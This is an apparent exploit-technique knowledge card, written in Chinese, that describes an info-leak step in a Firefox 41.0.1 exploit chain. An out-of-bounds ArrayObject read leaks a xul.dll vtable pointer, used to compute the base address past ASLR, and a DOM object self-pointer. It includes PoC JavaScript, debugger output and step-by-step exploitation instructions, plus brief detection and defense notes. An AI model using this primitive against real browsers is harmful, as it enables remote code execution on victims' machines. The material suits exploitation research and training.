---
id: binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-self-pointer-leak
title: 被破坏 ArrayObject 越界读相邻 DOM 对象：索引 30 取对象首 8 字节中的 xul 内指针减 41.0.1 基准 0x121deba0 得 xul.dll 基址，索引 35 取 +0x28 自指针泄 jemalloc 堆对象地址
type: scenario
domain: binary
path: binary/pwn/browser
technique: firefox-oob-arrayobject-dom-vftable-self-pointer-leak
tags:
- pwn
- browser
- firefox
- spidermonkey
- oob
- info-leak
- aslr
- xul
- vtable
- arrayobject
- javascript
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:07:42+08:00'
  notes: 已对照原文核对：索引 30 读相邻对象首 8 字节拆双 dword，0x69e0eba0 - 0x121deba0 得 ASLR 偏移，xul_base = 0x10000000 + 偏移 = 0x67c30000（与 lm m xul 一致）；索引 35（对象 +0x28）读自指针 0x15b11400 均与原文一致；无受影响版本声明，未设。重跑 dedup：与 EIP 卡互呈 likely_duplicate 为启发式（tag_overlap 0.6154 + cos 0.913，trigram 0.179/body 0.270 低），一为越界读泄地址、一为越界写控 EIP，属相邻不同原语，均保留。卡内无比赛/会议/作者/团队名。
url: /docs/binary/pwn/browser/binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-self-pointer-leak/
draft: false
kb_aliases:
- xul.dll 基址泄露
- SVGImageElement vftable 泄露
- ArrayObject 越界读泄露
- double_to_bytes 泄露指针
- DOM 对象自指针泄露
- xul base leak
- '0x121deba0'
- Firefox ASLR 绕过
---

## 一句话结论

用被溢出改大 length 的 ArrayObject 按索引直接读相邻 0x100 字节 `SVGImageElement`：索引 30（原数组只有 0..29 共 30 个元素）读到的 double 即该对象前 8 字节 —— 低 dword 是 `xul!mozilla::dom::SVGImageElement::vftable`（0x69e0cf70），高 dword 是 xul 内另一个指针（0x69e0eba0）；把 double 位模式拆成两个 dword 后，用 xul 内指针与 41.0.1 的已知基准 0x121deba0（即 RVA 0x21deba0，preferred base 0x10000000）相减得 ASLR 偏移，`xul_base = 0x10000000 + 偏移`（样例 0x67c30000，与 WinDBG `lm m xul` 一致）。索引 35（对象 +0x28）读到指向对象自身的指针（DOM 对象用于 GC 的字段），泄露对象在 jemalloc 堆中的地址，供后续构造伪 vtable / 伪字符串。

## 原理

- **越界读的来源**：相邻 ArrayObject 的 ObjectElements 头被溢出改为 initlen/capacity/length = 0x666 后，JS 索引范围从 30 个元素放大到 0x666；数组元素区在 0x15b11310，`index 30` 恰好是 0x15b11400 —— 相邻 SVGImageElement 的首 8 字节。
- **为什么读到的是 double**：jsval 规则是高 32 位 tag > 0xFFFFFF80 才按标签解释；这 8 字节的高 dword（0x69e0eba0 或其近邻）≤ 0xFFF00000，于是被当成 IEEE-754 double。JS 拿到的是“位模式等于这 8 字节”的 double，用 `double_to_bytes`（把 double 按 8 字节拆成两个 u32）再 `bytes_to_hex` 即可还原指针（原文未贴这两个 helper 的函数体，只给调用方式）。
- **xul.dll 是什么**：Firefox 主模块，包含 SpiderMonkey 与 Gecko（布局引擎）的全部代码，含所需 ROP gadget（原文提到其 PDB 有 641MB）。
- **基址算法（41.0.1 特定）**：原文取 `val_hex[1]`（高 dword = 0x69e0eba0），`known_xul_addr = 0x121deba0`（preferred base 0x10000000 下该指针的值，即 RVA 0x21deba0）；`aslr_offset = 0x69e0eba0 - 0x121deba0 = 0x57c30000`；`xul_base = 0x10000000 + aslr_offset = 0x67c30000`，同样例 WinDBG `lm m xul` 的 start 0x67c30000 一致。等价写法：`xul_base = leaked_ptr - RVA`（RVA = 0x21deba0）。
- **自指针（对象 +0x28）**：SVGImageElement 在 0x15b11400 处，+0x28 = 0x15b11428 存着 0x15b11400（对象自身地址）；原文说大多数 Firefox DOM 对象都有这种指向自身的指针，用于垃圾回收。索引 35 = 0x15b11310 + 35×8 = 0x15b11428，读到它即得到受害对象在 jemalloc 堆中的地址。
- **用途**：xul 基址用于 ROP / 找 gadget；对象地址用于算伪 vtable（EIP 卡）与伪字符串地址（任意读卡）。

## 触发条件

- 已有被改坏 ObjectElements 头的 ArrayObject，且其后紧跟 0x100 的 DOM 对象（见堆风水卡）。
- 目标版本各偏移（基准值、对象字段偏移）已知；41.0.1 的 0x121deba0、+0x28 等数值仅适用于该版本，其它版本需重新定位。
- 该 DOM 对象首个 8 字节位于 xul 模块内（带 vtable 的 C++ DOM 对象满足）。

## 利用步骤

1. 从 `pwned_index` 所在数组读 `container[pwned_index][30]`（double）。
2. 用 `double_to_bytes` / `bytes_to_hex` 把 8 字节拆成两个 dword（样例低 dword 0x69e0cf70 为 vftable，高 dword 0x69e0eba0 为另一个 xul 指针）。
3. 取 xul 内指针值，减 0x121deba0 得 ASLR 偏移，再加 preferred base 0x10000000 得 `xul_base`。
4. 用 WinDBG `lm m xul` 核对 start 地址（样例 0x67c30000）。
5. 读 `container[pwned_index][35]`，拆包得受害 SVGImageElement 的对象地址（样例 0x15b11400）。
6. 将 xul_base / obj_addr 交给后续的 vtable 覆写或伪字符串构造使用。

## PoC

```js
// 原文未贴 helper 函数体，下面是等价的常见实现（示意）
function double_to_bytes(d) {
    var buf = new ArrayBuffer(8), f64 = new Float64Array(buf), u32 = new Uint32Array(buf);
    f64[0] = d;
    return [u32[0], u32[1]];                                  // 低 dword, 高 dword
}
function bytes_to_hex(dwords) {
    return dwords.map(function (x) { return ("00000000" + x.toString(16)).slice(-8); });
}

// 原文代码：索引 30 读 vtable 区，索引 35 读对象 +0x28 的自指针
var val_hex = bytes_to_hex(double_to_bytes(container[pwned_index][30]));
var known_xul_addr = 0x121deba0;        // 41.0.1 specific
var leaked_xul_addr = parseInt(val_hex[1], 16);
var aslr_offset = leaked_xul_addr - known_xul_addr;
var xul_base = 0x10000000 + aslr_offset;
log("[*] leaked xul.dll base address: 0x" + xul_base.toString(16));

val_hex = bytes_to_hex(double_to_bytes(container[pwned_index][35]));
log("[*] victim SVGImageElement object is at: 0x" + val_hex[0]);
```

运行输出与 WinDBG 对照：

```
[*] corrupted array found at index: 31147
[*] leaked xul.dll base address: 0x67c30000
[*] victim SVGImageElement object is at: 0x15b11400

0:000> dds 15b11200
15b11200  69e0cf70 xul!mozilla::dom::SVGImageElement::vftable
0:000> lm m xul
start    end        module name
67c30000 6a162000   xul
```

对象内存（自指针就在 +0x28）：

```
15b11400  69e0cf70 69e0eba0 1a590ea0 00000000
15b11410  11bfc830 00000000 00020008 00000000
15b11420  00000000 00000000 15b11400 00000000   ; +0x28 = 0x15b11400（对象自身）
```

## 变体与关联

- 前置：[[binary-pwn-browser-firefox-jemalloc-hole-punch-dom-reclaim-arrayobject-metadata-oob]]（越界数组）、[[binary-pwn-browser-firefox-arrayobject-in-array-jemalloc-tenuring-spray]]。
- 后续：[[binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-overwrite-eip-control]]（用 obj_addr 构造伪 vtable 控 EIP）、[[binary-pwn-browser-firefox-fake-jsstring-uint32array-content-arbitrary-read]]（用 obj_addr 定位伪字符串）。
- 同引擎另一种泄基址思路：[[binary-pwn-browser-firefox-arraybuffer-length-corrupt-arb-rw-object-leak-virtualprotect]]（经 ArrayBuffer 任意读写后，用 NativeObject.elements 泄 xul 基址）；本卡是“越界 ArrayObject 直接读相邻 DOM 对象指针”。
- 变体：只要相邻对象首字段是模块指针即可泄基址；自指针字段偏移（+0x28）与基准常量都随版本变化，需用调试器（shadow `symbol`/`jerun`）重新定位。

## 检测与防御

- 版本相关：vtable 基准、对象字段偏移均为 41.0.1 特定；现代 Firefox 的 DOM 对象布局与 CFG（控制流防护）等缓解已变化。
- 检测：崩溃/内存取证中 ArrayObject 的 length/initlen/capacity 异常且相邻为 DOM 对象；调试器里可见 vftable 指针被下层 JS 越界读取。
- 防御：修复相邻溢出；对引擎数组元数据加边界/一致性检查、隔离堆；启用站点隔离与 ASLR 之外的指针校验（CFG）提高利用成本。
